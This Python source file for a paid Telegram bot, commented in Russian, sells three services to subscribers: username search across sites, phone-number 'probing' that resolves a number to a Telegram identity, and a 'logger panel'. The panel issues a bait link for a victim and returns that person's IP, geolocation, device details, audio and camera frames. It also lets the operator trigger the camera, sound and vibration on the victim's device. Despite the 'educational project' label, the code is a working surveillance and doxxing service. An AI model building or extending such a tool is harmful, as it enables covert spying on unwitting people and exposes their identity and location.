import telebot
from telebot import types
import random
import os
import sqlite3
import datetime
import string
import threading
import base64
import io
from flask import Flask

# --- ИМПОРТИРУЕМ НАШ СКРИПТ ШЕРЛОКА ---
import username_search

# --- ИМПОРТ ПРОБИВА ---
import prober

# --- НОВОЕ: модуль логгера и туннеля ---
import tunnel

# --- Настройка веб-сервера для Render ---
app = Flask(__name__)

@app.route('/')
def home():
    return "Bot is running"

# Берем токен из переменных окружения Render (безопасно!)
TOKEN = os.environ.get('TELEGRAM_TOKEN')
bot = telebot.TeleBot(TOKEN)

# --- ID администратора ---
ADMIN_ID = 5863785374  # <--- ЗАМЕНИ НА СВОЙ ID

# --- Настройка базы данных (SQLite) ---
def init_db():
    conn = sqlite3.connect('tokens.db')
    cursor = conn.cursor()
    cursor.execute('''CREATE TABLE IF NOT EXISTS tokens
                      (token TEXT PRIMARY KEY, days INTEGER, activated_by INTEGER, end_date TEXT)''')
    conn.commit()
    conn.close()

init_db()

# --- Функция генерации токена ---
def generate_token(days):
    letters = string.ascii_uppercase
    part1 = ''.join(random.choice(letters) for _ in range(4))
    part2 = ''.join(random.choice(string.digits) for _ in range(4))
    return f"VIP-{days}d-{part1}-{part2}"

# --- Проверка активной подписки ---
def check_subscription(user_id):
    conn = sqlite3.connect('tokens.db')
    cursor = conn.cursor()
    cursor.execute("SELECT end_date FROM tokens WHERE activated_by = ?", (user_id,))
    result = cursor.fetchone()
    conn.close()

    if not result or not result[0]:
        return False, None
    end_date = datetime.datetime.strptime(result[0], "%Y-%m-%d %H:%M:%S")
    if datetime.datetime.now() > end_date:
        return False, end_date
    return True, end_date

# --- Главное меню ---
def get_main_menu():
    markup = types.InlineKeyboardMarkup()
    btn_help = types.InlineKeyboardButton("📌 Помощь", callback_data='help')
    btn_about = types.InlineKeyboardButton("ℹ️ О боте", callback_data='about')
    btn_rate = types.InlineKeyboardButton("🎲 Оценить меня", callback_data='rate')
    btn_buy = types.InlineKeyboardButton("⭐ Купить подписку", callback_data='buy')
    btn_activate = types.InlineKeyboardButton("🔑 Активировать токен", callback_data='activate')
    btn_search = types.InlineKeyboardButton("🔍 Проверить ник", callback_data='search_nick')
    btn_phone = types.InlineKeyboardButton("📱 Пробив номера", callback_data='phone_probe')
    btn_logger = types.InlineKeyboardButton("🎛 Панель логгера", callback_data='logger_panel')

    markup.row(btn_help, btn_about)
    markup.row(btn_rate)
    markup.row(btn_buy, btn_activate)
    markup.row(btn_search, btn_phone)
    markup.row(btn_logger)
    return markup

# --- Обработка /start ---
@bot.message_handler(commands=['start'])
def start_message(message):
    bot.send_message(
        message.chat.id,
        f"Привет, {message.from_user.first_name}!\nЯ твой бот-помощник. Выбери действие:",
        reply_markup=get_main_menu()
    )

# --- Обработка кнопок ---
@bot.callback_query_handler(func=lambda call: True)
def callback_handler(call):
    bot.answer_callback_query(call.id)
    user_id = call.from_user.id

    if call.data == 'help':
        bot.edit_message_text(
            chat_id=call.message.chat.id, message_id=call.message.message_id,
            text="📌 <b>Помощь</b>\n\nКупи подписку и активируй токен, чтобы получить доступ к платным функциям (проверка ников, пробив, панель логгера).",
            parse_mode='HTML', reply_markup=get_main_menu()
        )
    elif call.data == 'about':
        bot.edit_message_text(
            chat_id=call.message.chat.id, message_id=call.message.message_id,
            text="ℹ️ <b>О боте</b>\n\nУчебный проект. Версия 4.1 (логгер в боте).",
            parse_mode='HTML', reply_markup=get_main_menu()
        )
    elif call.data == 'activate':
        msg = bot.send_message(call.message.chat.id, "Введи свой токен (например, VIP-7d-ABCD-1234):")
        bot.register_next_step_handler(msg, process_activate)
    elif call.data == 'buy':
        markup = types.InlineKeyboardMarkup()
        btn_3d = types.InlineKeyboardButton("3 дня - 400 ⭐", callback_data='pay_3')
        btn_7d = types.InlineKeyboardButton("Неделя - 800 ⭐", callback_data='pay_7')
        btn_30d = types.InlineKeyboardButton("Месяц - 2000 ⭐", callback_data='pay_30')
        btn_forever = types.InlineKeyboardButton("Навсегда - 6000 ⭐", callback_data='pay_36500')
        markup.add(btn_3d, btn_7d)
        markup.add(btn_30d)
        markup.add(btn_forever)
        bot.edit_message_text(
            chat_id=call.message.chat.id, message_id=call.message.message_id,
            text="Выбери срок подписки:", reply_markup=markup
        )
    elif call.data.startswith('pay_'):
        days = int(call.data.split('_')[1])
        price = {3: 400, 7: 800, 30: 2000, 36500: 6000}[days]
        prices = [types.LabeledPrice(label=f"Подписка на {days} дней", amount=price)]
        bot.send_invoice(
            chat_id=call.message.chat.id,
            title=f"VIP Подписка на {days} дней",
            description="После оплаты вы получите токен для активации.",
            invoice_payload=f"payload_{days}",
            provider_token="",
            currency="XTR",
            prices=prices
        )
    elif call.data == 'search_nick':
        ok, end_date = check_subscription(user_id)
        if not ok:
            bot.edit_message_text(
                chat_id=call.message.chat.id, message_id=call.message.message_id,
                text="⛔ У тебя нет активной подписки. Купи её в меню, чтобы пользоваться проверкой ников.",
                reply_markup=get_main_menu()
            )
            return
        msg = bot.send_message(call.message.chat.id, "Введи никнейм, который хочешь проверить (без @):")
        bot.register_next_step_handler(msg, process_nick_search)

    elif call.data == 'phone_probe':
        ok, end_date = check_subscription(user_id)
        if not ok:
            bot.edit_message_text(
                chat_id=call.message.chat.id, message_id=call.message.message_id,
                text="⛔ У тебя нет активной подписки. Купи её в меню, чтобы пользоваться пробивом.",
                reply_markup=get_main_menu()
            )
            return
        msg = bot.send_message(call.message.chat.id, "Введи номер в формате +79...:")
        bot.register_next_step_handler(msg, process_phone_probe)

    # --- НОВОЕ: ПАНЕЛЬ ЛОГГЕРА В САМОМ БОТЕ ---
    elif call.data == 'logger_panel':
        ok, end_date = check_subscription(user_id)
        if not ok:
            bot.edit_message_text(
                chat_id=call.message.chat.id, message_id=call.message.message_id,
                text="⛔ У тебя нет активной подписки. Купи её, чтобы пользоваться панелью логгера.",
                reply_markup=get_main_menu()
            )
            return

        url = tunnel.get_tunnel_url()
        if not url:
            bot.edit_message_text(
                chat_id=call.message.chat.id, message_id=call.message.message_id,
                text="⏳ Туннель ещё поднимается. Подожди 15 секунд и нажми снова.",
                reply_markup=get_main_menu()
            )
            return

        markup = types.InlineKeyboardMarkup()
        markup.row(types.InlineKeyboardButton("🔊 Включить звук", callback_data='lg_alarm_on'),
                   types.InlineKeyboardButton("🔇 Выключить звук", callback_data='lg_alarm_off'))
        markup.row(types.InlineKeyboardButton("🗣 Сказать привет", callback_data='lg_say'),
                   types.InlineKeyboardButton("📳 Вибрация", callback_data='lg_vibrate'))
        markup.row(types.InlineKeyboardButton("📷 Снять кадр", callback_data='lg_cam'),
                   types.InlineKeyboardButton("📸 Последний кадр", callback_data='lg_lastcam'))
        markup.row(types.InlineKeyboardButton("📊 Отчёты", callback_data='lg_reports'))
        markup.row(types.InlineKeyboardButton("🌐 Ссылка-приманка", url=f"{url}/"))
        markup.row(types.InlineKeyboardButton("⬅️ Назад", callback_data='back_main'))

        bot.edit_message_text(
            chat_id=call.message.chat.id, message_id=call.message.message_id,
            text=f"🎛 <b>Панель логгера</b>\n\nСсылка для друга:\n<code>{url}/</code>\n\nКнопки ниже — управление.",
            parse_mode='HTML', reply_markup=markup
        )

    elif call.data == 'lg_alarm_on':
        tunnel.send_command('alarm', True)
        bot.send_message(call.message.chat.id, "🔊 Звук включён.")
    elif call.data == 'lg_alarm_off':
        tunnel.send_command('alarm', False)
        bot.send_message(call.message.chat.id, "🔇 Звук выключен.")
    elif call.data == 'lg_say':
        tunnel.send_command('say', 'привет')
        bot.send_message(call.message.chat.id, "🗣 Говорю привет...")
    elif call.data == 'lg_vibrate':
        tunnel.send_command('vibrate')
        bot.send_message(call.message.chat.id, "📳 Вибрация отправлена.")
    elif call.data == 'lg_cam':
        tunnel.send_command('cam')
        bot.send_message(call.message.chat.id, "📷 Снимаю кадр...")
    elif call.data == 'lg_reports':
        reports = tunnel.get_reports()
        if not reports:
            bot.send_message(call.message.chat.id, "📭 Отчётов пока нет.")
            return
        last = reports[-1]
        body = last.get("body", {})
        text = (
            f"📊 <b>Последний отчёт</b>\n\n"
            f"IP: {last.get('ip')}\n"
            f"Время: {last.get('at')}\n"
            f"Экран: {body.get('screen')}\n"
            f"Батарея: {body.get('battery')}\n"
            f"Сеть: {body.get('network')}\n"
            f"Гео: {body.get('geo')}\n"
            f"Аудио: {body.get('audio')}"
        )
        bot.send_message(call.message.chat.id, text[:4000], parse_mode='HTML')
    elif call.data == 'lg_lastcam':
        reports = tunnel.get_reports()
        if not reports:
            bot.send_message(call.message.chat.id, "📭 Отчётов нет.")
            return
        frame = None
        for r in reversed(reports):
            cam = (r.get("body") or {}).get("camera") or {}
            if cam.get("frame"):
                frame = cam["frame"]
                break
        if not frame:
            bot.send_message(call.message.chat.id, "📷 Кадра нет. Сначала «Снять кадр» (друг должен быть на лендинге и нажать кнопку).")
            return
        b64 = frame.split(",")[1]
        img = io.BytesIO(base64.b64decode(b64))
        bot.send_photo(call.message.chat.id, img, caption="📸 Последний кадр")
    elif call.data == 'back_main':
        bot.edit_message_text(
            chat_id=call.message.chat.id, message_id=call.message.message_id,
            text="Главное меню:", reply_markup=get_main_menu()
        )

# --- Обработка успешной оплаты ---
@bot.message_handler(content_types=['successful_payment'])
def got_payment(message):
    days = int(message.successful_payment.invoice_payload.split('_')[1])
    token = generate_token(days)
    conn = sqlite3.connect('tokens.db')
    cursor = conn.cursor()
    cursor.execute("INSERT INTO tokens (token, days) VALUES (?, ?)", (token, days))
    conn.commit()
    conn.close()
    bot.send_message(
        message.chat.id,
        f"✅ Оплата прошла! Твой токен для активации:\n\n<code>{token}</code>\n\nНажми кнопку «Активировать токен», чтобы ввести его.",
        parse_mode='HTML'
    )

# --- Обработка активации токена ---
def process_activate(message):
    token = message.text.strip()
    conn = sqlite3.connect('tokens.db')
    cursor = conn.cursor()
    cursor.execute("SELECT days, activated_by, end_date FROM tokens WHERE token = ?", (token,))
    result = cursor.fetchone()
    if not result:
        bot.reply_to(message, "❌ Такой токен не найден.")
    elif result[1] is not None:
        bot.reply_to(message, "❌ Этот токен уже активирован кем-то другим.")
    else:
        days = result[0]
        end_date = (datetime.datetime.now() + datetime.timedelta(days=days)).strftime("%Y-%m-%d %H:%M:%S")
        cursor.execute("UPDATE tokens SET activated_by = ?, end_date = ? WHERE token = ?", (message.from_user.id, end_date, token))
        conn.commit()
        bot.reply_to(message, f"✅ Токен активирован! Подписка действует до: {end_date}")
    conn.close()

# --- ФУНКЦИЯ ЗАПУСКА ШЕРЛОКА ---
def process_nick_search(message):
    nick = message.text.strip().replace('@', '')
    msg = bot.reply_to(message, f"🔍 Ищу ник <b>{nick}</b> на разных платформах... Пожалуйста, подожди.", parse_mode='HTML')
    try:
        results = username_search.search(nick, workers=10)
        response = f"🔎 <b>Результаты для {nick}:</b>\n\n"
        for r in results:
            if r['status'] == 'taken':
                response += f"✅ {r['site']}: Занят\n"
            elif r['status'] == 'free':
                response += f"❌ {r['site']}: Свободен\n"
        if len(response) > 4000:
            response = response[:4000] + "\n\n... (список обрезан)"
        bot.edit_message_text(chat_id=msg.chat.id, message_id=msg.message_id, text=response, parse_mode='HTML')
    except Exception as e:
        bot.edit_message_text(chat_id=msg.chat.id, message_id=msg.message_id, text=f"❌ Ошибка при проверке: {e}")

# --- ФУНКЦИЯ ПРОБИВА НОМЕРА ---
def process_phone_probe(message):
    phone = message.text.strip()
    if not phone.startswith('+'):
        bot.reply_to(message, "❌ Нужен формат с плюсом: +79...")
        return
    msg = bot.reply_to(message, f"🔍 Проверяю {phone} в Telegram...")
    result = prober.tg_lookup_sync(phone)
    if result.get("error"):
        bot.edit_message_text(chat_id=msg.chat.id, message_id=msg.message_id, text=f"⚠️ {result['error']}")
        return
    if result["exists"]:
        text = (
            f"✅ <b>Найден в Telegram</b>\n\n"
            f"ID: <code>{result['id']}</code>\n"
            f"Юзер: @{result['username'] or '—'}\n"
            f"Имя: {result['name'] or '—'}"
        )
    else:
        text = "❌ В Telegram не найден (или скрыт настройками)."
    bot.edit_message_text(chat_id=msg.chat.id, message_id=msg.message_id, text=text, parse_mode='HTML')

# --- РЕЖИМ РАЗРАБОТЧИКА ---
@bot.message_handler(commands=['admin'])
def admin_panel(message):
    if message.from_user.id != ADMIN_ID:
        bot.reply_to(message, "⛔ У тебя нет доступа.")
        return
    bot.reply_to(message, "👑 Режим разработчика активирован.\n/gen_3, /gen_7, /gen_30, /gen_36500 — выдать токен\n/link — ссылка туннеля")

@bot.message_handler(commands=['gen_3', 'gen_7', 'gen_30', 'gen_36500'])
def admin_gen(message):
    if message.from_user.id != ADMIN_ID:
        return
    days = int(message.text.split('_')[1])
    token = generate_token(days)
    conn = sqlite3.connect('tokens.db')
    cursor = conn.cursor()
    cursor.execute("INSERT INTO tokens (token, days) VALUES (?, ?)", (token, days))
    conn.commit()
    conn.close()
    bot.reply_to(message, f"Сгенерирован токен на {days} дней:\n<code>{token}</code>", parse_mode='HTML')

@bot.message_handler(commands=['link'])
def admin_link(message):
    if message.from_user.id != ADMIN_ID:
        return
    url = tunnel.get_tunnel_url()
    if not url:
        bot.reply_to(message, "⏳ Туннель ещё поднимается.")
    else:
        bot.reply_to(message, f"Ссылка логгера:\n{url}")

# --- РОФЛЕР (ОЦЕНКА) ---
@bot.message_handler(content_types=['text'])
def handle_text(message):
    text = message.text
    if text.startswith('/'):
        return
    score = random.randint(0, 10)
    if score >= 8: phrases = ["Ого, это просто шедевр! 🔥", "Братан, ты гений. 🤯", "Вот это уровень! 👑"]
    elif score >= 4: phrases = ["Ну, сойдет. Среднячок. 🤷‍♂️", "Не фонтан, но и не дно. 😅", "Твердая четверка. 👍"]
    else: phrases = ["Это полный кринж. 🤢", "Брат, ты вообще старался? 💀", "Мне жаль твою клавиатуру. 😂"]
    bot.reply_to(message, f"📊 <b>Анализ завершен:</b>\n\nТвой текст: <i>«{text}»</i>\n\nОценка: <b>{score}/10</b>\nВердикт: {random.choice(phrases)}", parse_mode='HTML')

# --- Запуск ---
if __name__ == "__main__":
    tunnel.start_servers()
    threading.Thread(target=bot.infinity_polling, daemon=True).start()
    port = int(os.environ.get('PORT', 5000))
    app.run(host='0.0.0.0', port=port)
